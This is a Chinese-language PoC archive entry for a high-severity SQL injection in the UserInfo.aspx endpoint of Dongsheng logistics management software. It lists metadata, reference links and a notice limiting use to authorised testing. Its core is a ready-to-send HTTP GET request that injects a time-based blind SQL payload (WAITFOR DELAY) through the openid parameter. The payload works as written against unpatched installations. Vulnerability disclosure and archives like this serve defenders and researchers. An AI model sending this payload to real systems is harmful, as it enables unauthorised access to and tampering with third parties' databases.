---
title: 东胜物流软件 UserInfo.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2025-10-24'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981548900175187968
biupoc_url: https://poc.biu.life/ti/Kr7vW3kTRmnFalRXUVOqae6AI4uuagrwfkG589WiXOS8fRiouV2wxuUlKVWOJtin-EAp3fKkA0AJcwUuVP0vyNjdFFvYwSbAeIEd
references:
- https://www.wlaqsys.com/archives/12189
- https://blog.anhunsec.cn/fx/18.html
- https://cn-sec.com/archives/4633573.html
- https://cn-sec.com/archives/tag/userinfo-aspx
- https://github.com/adysec/POC
- https://starmap.dbappsecurity.com.cn/info/7130
---

# 东胜物流软件 UserInfo.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kr7vW3kTRmnFalRXUVOqae6AI4uuagrwfkG589WiXOS8fRiouV2wxuUlKVWOJtin-EAp3fKkA0AJcwUuVP0vyNjdFFvYwSbAeIEd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-10-24
- **PoC 状态**：Public

## 描述

东胜物流软件 UserInfo.aspx SQL注入漏洞

## PoC

```http
GET /Areas/Mobile/Views/Login/UserInfo.aspx?openid=1%27WAITFOR%20DELAY%20%270:0:5%27-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-userinfo-aspx-sql注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-userinfo-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981548900175187968
- https://www.wlaqsys.com/archives/12189
- https://blog.anhunsec.cn/fx/18.html
- https://cn-sec.com/archives/4633573.html
- https://cn-sec.com/archives/tag/userinfo-aspx
- https://github.com/adysec/POC
- https://starmap.dbappsecurity.com.cn/info/7130
